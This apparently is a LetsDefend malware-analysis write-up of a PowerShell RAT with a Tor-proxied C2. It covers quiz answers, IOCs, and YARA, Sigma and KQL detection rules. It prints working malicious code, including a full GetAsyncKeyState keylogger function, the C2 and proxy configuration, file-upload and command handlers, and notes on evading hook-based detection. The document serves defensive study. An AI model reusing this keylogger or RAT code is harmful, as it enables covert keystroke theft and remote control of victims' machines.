---
tags:
  - SOC
  - LetsDefend
  - blue-team
  - malware-analysis
  - static-analysis
  - powershell
  - keylogger
  - rat
  - socks5
  - tor
  - user32
  - c2
  - mitre-t1056-001
  - mitre-t1090-001
  - mitre-t1059-001
  - mitre-t1547
difficulty: Easy
platform: LetsDefend
date: 2026-05-09
status: Closed
verdict: Malicious — PowerShell RAT with Keylogger, Screenshot, File Transfer, and Tor-Proxied C2
alert_id: LD-PowerShell-Keylogger
---

# PowerShell Keylogger — LetsDefend

## Summary

A PowerShell RAT script was analyzed via direct source code reading — no decompilation or extraction required. The malware connects to a Tor hidden service (`*.onion`) via a SOCKS5 proxy at `37.143.129.165:9050`, routing all C2 traffic through the Tor network for anonymization. It implements a full RAT feature set: keylogging via Win32 `GetAsyncKeyState` API (capturing to `keylog.txt`), screen capture, bidirectional file transfer, arbitrary PowerShell/CMD execution, and Base64-encoded command communication. Persistence is handled via a `persist` command received from the operator. The script uses a two-tier reconnection loop: 30-second retry on connection errors, 60-second restart on fatal errors. All 8 questions were answered from a single source code read — the fastest possible analysis format.

---

## Artifact Metadata

| Field | Value |
|---|---|
| File type | PowerShell script (.ps1) |
| C2 protocol | SOCKS5 → Tor → `.onion` hidden service |
| C2 address | `opioem3zmp3bgx3qjqkh6vimkdoerrwh3uhawklm5ndv5e7k3t4edbqd.onion` |
| C2 port | 9999 |
| Proxy | `37.143.129.165:9050` (SOCKS5/Tor) |
| Language | PowerShell + inline C# (Add-Type) |
| Analysis method | Direct source code reading |

---

## Flags / Answers

| # | Question | Answer |
|---|---|---|
| 1 | Proxy port | `9050` |
| 2 | Function for starting keylogging | `Start-Keylogger` |
| 3 | Keylog data file | `keylog.txt` |
| 4 | Persistence command | `persist` |
| 5 | Upload command | `upload:` |
| 6 | IP address filter regex | `^(127\.|169\.254\.)` |
| 7 | DLL imported for keylogging | `user32.dll` |
| 8 | Seconds before re-establishing connection | `60` |

---

## IOCs Extracted

| Indicator | Type | Notes |
|---|---|---|
| `opioem3zmp3bgx3qjqkh6vimkdoerrwh3uhawklm5ndv5e7k3t4edbqd.onion` | Tor hidden service | C2 server |
| `37.143.129.165` | IP | SOCKS5/Tor proxy |
| `9050` | Port | Tor SOCKS5 proxy port |
| `9999` | Port | C2 server port |
| `$env:temp\keylog.txt` | File path | Keylogger output file |
| `user32.dll` | DLL | Win32 keyboard API library |
| `GetAsyncKeyState` | Win32 API | Key state polling |
| `MapVirtualKey` | Win32 API | Virtual key to scan code translation |
| `ToUnicode` | Win32 API | Key code to character translation |
| `GetKeyboardState` | Win32 API | Full keyboard state retrieval |

---

## Script Architecture

```
params:
  $serverAddress = <.onion address>    ← C2 over Tor
  $serverPort    = 9999
  $proxyAddress  = 37.143.129.165      ← SOCKS5/Tor proxy
  $proxyPort     = 9050                ← Q1

Inline C# class (Add-Type):
  SocksProxy::ConnectThrough()         ← SOCKS5 handshake + connect

PowerShell functions:
  Cap-Sc           → screenshot via System.Windows.Forms
  Encode-Data      → Base64 encode (Unicode)
  Decode-Data      → Base64 decode
  Execute-CommandInMemory → Invoke-Expression (fileless execution)
  Get-SystemInfo   → OS, hostname, username, IP → JSON
  Start-Keylogger  → Win32 keylogging via GetAsyncKeyState ← Q2
  Stop-Keylogger   → stops keylog job
  Get-KeylogData   → reads + deletes keylog.txt
  Establish-Connection → main C2 loop

Main loop (outer):
  while($true) {
    Establish-Connection(...)
    catch → Start-Sleep -Seconds 60   ← Q8 (fatal error restart)
  }

Command dispatch (in Establish-Connection):
  "exit"          → terminate
  "screenshot"    → Cap-Sc → base64 → send
  "powershell:"   → Invoke-Expression
  "shell:"        → cmd.exe /c
  "upload:"       → write file from base64  ← Q5
  "download:"     → read file → base64 → send
  "keylog_start"  → Start-Keylogger
  "keylog_dump"   → Get-KeylogData → send
  "persist"       → persistence (external)  ← Q4
  default         → Execute-CommandInMemory
```

---

## Step 1 — Configuration Parameters (Q1)

```powershell
param (
    [string]$serverAddress = "opioem3zmp3bgx3qjqkh6vimkdoerrwh3uhawklm5ndv5e7k3t4edbqd.onion",
    [int]$serverPort = 9999,
    [string]$proxyAddress = "37.143.129.165",
    [int]$proxyPort = 9050
)
```

**Q1 — Proxy port: `9050`**

Port 9050 is the default SOCKS5 port for the Tor daemon (`tor.exe` / `tor`). All C2 traffic routes through the SOCKS5 proxy at `37.143.129.165:9050` before reaching the `.onion` hidden service — the actual C2 server is never directly reachable and its real IP is unknown.

> [!note]
> **Port 9050 is the canonical Tor SOCKS5 proxy port.** Malware communicating through port 9050 is almost certainly using Tor for C2 anonymization. The `.onion` C2 address confirms this — `.onion` addresses are only resolvable through the Tor network. This combination (SOCKS5 proxy + .onion C2) makes C2 takedown and attribution significantly harder, as there is no clearnet infrastructure to seize.

---

## Step 2 — Keylogging Implementation (Q2, Q3, Q7)

```powershell
function Start-Keylogger {
    $global:keylogger_active = $true
    $global:captured_keys = ""
    $signature = @"
    [DllImport("user32.dll", CharSet=CharSet.Auto, ExactSpelling=true)]
    public static extern short GetAsyncKeyState(int virtualKeyCode);
    [DllImport("user32.dll", CharSet=CharSet.Auto)]
    public static extern int GetKeyboardState(byte[] keystate);
    [DllImport("user32.dll", CharSet=CharSet.Auto)]
    public static extern int MapVirtualKey(uint uCode, int uMapType);
    [DllImport("user32.dll", CharSet=CharSet.Auto)]
    public static extern int ToUnicode(uint wVirtKey, uint wScanCode, byte[] lpkeystate,
        System.Text.StringBuilder pwszBuff, int cchBuff, uint wFlags);
"@
    $API = Add-Type -MemberDefinition $signature -Name 'Win32' -Namespace API -PassThru
    $job = Start-Job -ScriptBlock {
        while ($true) {
            Start-Sleep -Milliseconds 40
            for ($ascii = 9; $ascii -le 254; $ascii++) {
                $state = $API::GetAsyncKeyState($ascii)
                if ($state -eq -32767) {
                    $virtualKey = $API::MapVirtualKey($ascii, 3)
                    $kbstate = New-Object Byte[] 256
                    $API::GetKeyboardState($kbstate)
                    $mychar = New-Object System.Text.StringBuilder
                    $success = $API::ToUnicode($ascii, $virtualKey, $kbstate, $mychar, $mychar.Capacity, 0)
                    if ($success) {
                        [System.IO.File]::AppendAllText("$env:temp\keylog.txt", $mychar,
                            [System.Text.Encoding]::Unicode)
                    }
                }
            }
        }
    } -ArgumentList $API
    return $job
}
```

**Q2 — Keylogging function: `Start-Keylogger`**
**Q3 — Keylog file: `keylog.txt`** (stored at `$env:temp\keylog.txt`)
**Q7 — DLL: `user32.dll`**

**How the keylogger works:**
1. Imports four Win32 APIs from `user32.dll` via inline C# `DllImport`
2. Runs as a background `Start-Job` (separate PowerShell runspace — doesn't block main loop)
3. Polls every 40ms, iterating virtual key codes 9–254
4. `GetAsyncKeyState($ascii)` returns `-32767` when a key was just pressed (most recent press not yet processed)
5. `MapVirtualKey` converts the virtual key code to a scan code
6. `GetKeyboardState` captures the current state of all keys (for modifier detection — Shift, Caps Lock, etc.)
7. `ToUnicode` converts the virtual key + scan code + keyboard state → actual Unicode character
8. Appends the character to `$env:temp\keylog.txt`

> [!note]
> **`GetAsyncKeyState` returning `-32767` (0x8001) means the key was pressed since the last call.** The return value is a `short` (16-bit): bit 15 set = key is currently down; bit 0 set = key was pressed since the last `GetAsyncKeyState` call. `-32767` in signed short = `0x8001` = both bits set = key currently down AND newly pressed. This is the standard polling-based keylogger pattern — no hooks required, no elevated privileges needed.

> [!tip]
> **Polling-based keyloggers (GetAsyncKeyState) are harder to detect than hook-based ones (SetWindowsHookEx).** Hook-based keyloggers insert into the OS hook chain and are visible via `GetWindowsHookList`. Polling-based loggers just call an API in a loop — no hook registration, no visible system-level artifact. Detection requires behavioral analysis: a process making thousands of `GetAsyncKeyState` calls per second, or monitoring file writes to `%TEMP%\keylog.txt`.

---

## Step 3 — Command Dispatch (Q4, Q5)

```powershell
elseif ($command.StartsWith("upload:")) {
    $parts = $command.Split(":")
    $filePath = $parts[1]
    $fileData = $parts[2]
    [System.IO.File]::WriteAllBytes($filePath, [Convert]::FromBase64String($fileData))
    $writer.WriteLine("File uploaded successfully")
}
elseif ($command -eq "persist") {
    $writer.WriteLine("Persistence mechanism is managed separately")
}
```

**Q4 — Persistence command: `persist`**
**Q5 — Upload command: `upload:`**

The `upload:` command receives a file from the C2 operator — format is `upload:<path>:<base64data>`. This allows the operator to push files (additional tools, updated malware, etc.) to the victim.

The `persist` command stub acknowledges persistence but delegates to an external mechanism. The persistence implementation is handled separately — likely a `schtasks` or registry Run key command sent via the `powershell:` or `shell:` command channels.

> [!note]
> **"upload" in a RAT context means uploading TO the victim, not FROM.** From the operator's perspective: `upload:` pushes a file to the victim machine. `download:` pulls a file from the victim. This naming is from the C2 server's perspective (operator-centric). From a network analysis perspective, `download:` is the exfiltration command — it's what sends victim data to the operator.

---

## Step 4 — System Information and IP Filtering (Q6)

```powershell
function Get-SystemInfo {
    $info = @{
        "os"       = [System.Environment]::OSVersion.ToString()
        "hostname" = [System.Environment]::MachineName
        "username" = [System.Environment]::UserName
        "ip"       = (Get-NetIPAddress | Where-Object {
                        $_.AddressFamily -eq "IPv4" -and
                        $_.IPAddress -notmatch "^(127\.|169\.254\.)"
                     } | Select-Object -First 1).IPAddress
    }
    return $info | ConvertTo-Json -Compress
}
```

**Q6 — IP filter regex: `^(127\.|169\.254\.)`**

The regex filters out:
- `127.*` — loopback addresses (localhost)
- `169.254.*` — APIPA addresses (Automatic Private IP Addressing, assigned when DHCP fails)

This ensures the script reports the victim's actual routable IP, not a local-only address. The system info is sent to the C2 immediately on connection: `$writer.WriteLine("SYSINFO:$sysInfo")`.

---

## Step 5 — Reconnection Logic (Q8)

```powershell
# INNER loop (Establish-Connection catch block)
catch {
    Write-Error "Connection error: $_"
    if ($keylogger_job) { Stop-Keylogger $keylogger_job }
    Start-Sleep -Seconds 30  # Attendre avant de tenter une reconnexion
}

# OUTER loop (main script catch block)
while ($true) {
    try {
        Establish-Connection -ip $serverAddress -port $serverPort `
            -proxyIp $proxyAddress -proxyPort $proxyPort
    }
    catch {
        Write-Error "Fatal error: $_"
        Start-Sleep -Seconds 60  # Attendre avant de redémarrer complètement
    }
}
```

**Q8 — Reconnect delay: `60` seconds**

Two sleep values exist:
- **30 seconds** — inner catch in `Establish-Connection`: retry connecting after a connection error
- **60 seconds** — outer catch in the main `while($true)` loop: full restart after a fatal error

The room considers the outer loop's 60 seconds as the "re-establishing connection" delay — this is the value that governs how long before the entire connection process restarts from scratch.

> [!note]
> **Two-tier reconnection loops are standard RAT resilience design.** The inner loop handles transient connection failures (network blip, server temporarily unavailable) with a shorter retry. The outer loop handles fatal errors (exceptions that bubble up, catastrophic failures) with a longer delay before complete restart. This ensures the malware recovers from both minor interruptions and major failures while avoiding rapid reconnection loops that could trigger rate-limit detection.

---

## Full Command Reference

| Command | Action |
|---|---|
| `exit` | Terminate connection and stop keylogger |
| `screenshot` | Capture screen → base64 → send → `SCREENSHOT_END` |
| `powershell:<cmd>` | Execute via `Invoke-Expression` |
| `shell:<cmd>` | Execute via `cmd.exe /c` |
| `upload:<path>:<b64data>` | Write base64-decoded file to victim |
| `download:<path>` | Read file → base64 → send |
| `keylog_start` | Start `Start-Keylogger` background job |
| `keylog_dump` | Read and send `keylog.txt` → `KEYLOG_END` |
| `persist` | Trigger persistence (stub — external implementation) |
| `<anything else>` | `Execute-CommandInMemory` (base64-decode then `Invoke-Expression`) |

---

## Detection Engineering

### YARA rule — PowerShell RAT with Tor C2

```yara
rule PowerShell_RAT_Tor_Keylogger {
    meta:
        description = "Detects PowerShell RAT with Tor SOCKS5 proxy and GetAsyncKeyState keylogger"
        author = "Larry P"
        date = "2026-05-09"

    strings:
        $socks5 = "SocksProxy" ascii
        $tor_port = "9050" ascii
        $onion = ".onion" ascii
        $keylog_func = "Start-Keylogger" ascii
        $keylog_file = "keylog.txt" ascii
        $get_async = "GetAsyncKeyState" ascii
        $user32 = "user32.dll" ascii
        $upload = "upload:" ascii
        $download = "download:" ascii
        $b64_encode = "ToBase64String" ascii

    condition:
        4 of them
}
```

### Sigma rule — Suspicious PowerShell with keylogger APIs

```yaml
title: PowerShell Importing user32.dll for Keyboard State Polling
id: <generate-uuid>
status: experimental
description: |
  Detects PowerShell scripts importing GetAsyncKeyState or GetKeyboardState
  from user32.dll via Add-Type DllImport — a keylogger pattern that requires
  no elevated privileges and leaves no hook-based artifacts.
author: Larry P
date: 2026-05-09
logsource:
  product: windows
  service: powershell
detection:
  selection:
    EventID: 4104  # ScriptBlockLogging
    ScriptBlockText|contains|all:
      - 'GetAsyncKeyState'
      - 'user32.dll'
      - 'DllImport'
  condition: selection
falsepositives:
  - Security tooling testing keyboard hook detection
  - Legitimate accessibility software written in PowerShell (extremely rare)
level: high
tags:
  - attack.collection
  - attack.t1056.001
```

### KQL — Hunt for keylog file creation

```kql
// Hunt for keylog.txt creation in temp directories
DeviceFileEvents
| where Timestamp > ago(30d)
| where FileName =~ "keylog.txt"
| where FolderPath has_any (@"\Temp\", @"\AppData\Local\Temp\", @"\Windows\Temp\")
| project Timestamp, DeviceName, FolderPath, FileName, InitiatingProcessFileName, InitiatingProcessCommandLine

// Hunt for PowerShell making SOCKS5 connections (port 9050)
DeviceNetworkEvents
| where Timestamp > ago(30d)
| where InitiatingProcessFileName =~ "powershell.exe"
| where RemotePort == 9050
| project Timestamp, DeviceName, RemoteIP, RemotePort, InitiatingProcessCommandLine

// Hunt for PowerShell script block with .onion addresses
DeviceEvents
| where ActionType == "PowerShellCommand"
| where Timestamp > ago(30d)
| where AdditionalFields has ".onion"
| project Timestamp, DeviceName, AdditionalFields
```

---

## Key Concepts

**SOCKS5 proxy for Tor routing**
SOCKS5 (Simple Open Communication System, version 5) is a proxy protocol that supports any TCP connection through a proxy server. The malware implements a raw SOCKS5 client in C# using `Add-Type`, connecting to `37.143.129.165:9050` (a Tor relay or exit node acting as a SOCKS5 proxy) then requesting a connection to the `.onion` C2. The inline SOCKS5 handshake (bytes `0x05 0x01 0x00` for auth negotiation, then the connection request) is the standard Tor SOCKS5 protocol. This routes all C2 traffic through the Tor anonymization network, making the real C2 server unidentifiable and the traffic difficult to block without blocking Tor entirely.

**Polling-based keylogging without hooks**
`GetAsyncKeyState` polls the state of individual virtual keys without requiring a system-level hook. The return value's bit 0 indicates the key was pressed since the last call — polling at 40ms intervals (25 times/second) is fast enough to capture all typical typing speeds. Unlike `SetWindowsHookEx`-based keyloggers (which insert into the Windows hook chain and are detectable via hook enumeration), polling-based loggers have no persistent system registration. They require no elevated privileges — standard user access to `user32.dll` is sufficient.

**Inline C# via Add-Type for Win32 API access**
PowerShell's `Add-Type -MemberDefinition` compiles C# code at runtime, enabling direct Win32 API calls via P/Invoke `[DllImport]`. This technique avoids the need for separate DLLs or executables — the entire keylogging API interface is compiled in memory and never written to disk as a standalone binary. It's a standard PowerShell malware technique for accessing low-level Windows APIs that PowerShell cmdlets don't expose natively.

**Background jobs for non-blocking keylogging**
`Start-Job` runs the keylogging loop in a separate PowerShell runspace (its own thread). This allows the main script to continue processing C2 commands while the keylogger captures keystrokes independently. The job handle is stored in `$keylogger_job` and passed to `Stop-Keylogger` when the operator sends `exit` or the connection drops. The keylog data is written directly to `$env:temp\keylog.txt` and read/deleted by `Get-KeylogData` when the operator sends `keylog_dump`.

**Two-tier reconnection resilience**
The script uses nested `while($true)` loops with different sleep intervals. The inner loop (30 seconds) handles transient failures inside `Establish-Connection` — network interruptions, server restarts. The outer loop (60 seconds) handles fatal exceptions that propagate out of `Establish-Connection` entirely. This design ensures the malware persists through a wide range of failure modes. The French comments ("Attendre avant de tenter une reconnexion" / "Attendre avant de redémarrer complètement") suggest a French-speaking developer.

---

## Calibration Notes

**Q8 required distinguishing two sleep values:**

| Sleep | Location | Value | Purpose |
|---|---|---|---|
| Inner catch | `Establish-Connection` | 30 seconds | Retry after connection error |
| Outer catch | Main `while($true)` | 60 seconds | Restart after fatal error |

The room asked "how many seconds before re-establishing a connection" — the outer loop's 60 seconds governs the full re-establishment of the connection process. The 30-second sleep is a retry within an existing (but failed) connection attempt.

---

## Lessons Learned

1. **PowerShell malware is the fastest static analysis format — it's plaintext.** No decompilation, no strings extraction, no tooling. `Get-Content script.ps1` and read it. All 8 questions answered in one pass.

2. **Two sleep values in a RAT script serve different purposes.** Identify which loop each sleep is in before answering "reconnect delay" questions. The outer loop governs full re-establishment; the inner loop governs retry within a failed connection.

3. **`GetAsyncKeyState` keyloggers need no hooks and no elevated privileges.** Standard user access to `user32.dll` is sufficient. Detection requires behavioral monitoring (file creation in `%TEMP%`, high-frequency API polling) not hook enumeration.

4. **"upload" in RAT context is FROM the operator TO the victim.** Naming is operator-centric. `upload:` delivers attacker tools to the victim; `download:` exfiltrates victim data to the operator.

5. **SOCKS5 + `.onion` C2 means no clearnet infrastructure to block or seize.** Detection must be behavioral (PowerShell connecting to port 9050, keylog file creation) since DNS/IP blocking is ineffective against Tor hidden services.

6. **French comments in malware narrow the threat actor profile.** "Attendre avant de tenter une reconnexion" and "Envoyer les informations système" indicate a French-speaking developer — useful attribution context.

---

## Tools Used

| Tool | Purpose |
|---|---|
| Direct source reading | Primary analysis — PowerShell is plaintext |
| `Get-Content` | Read the script file |

---

*LetsDefend — PowerShell Keylogger | Verdict: Malicious — PowerShell RAT with Tor-proxied C2, polling keylogger, screenshot, bidirectional file transfer*
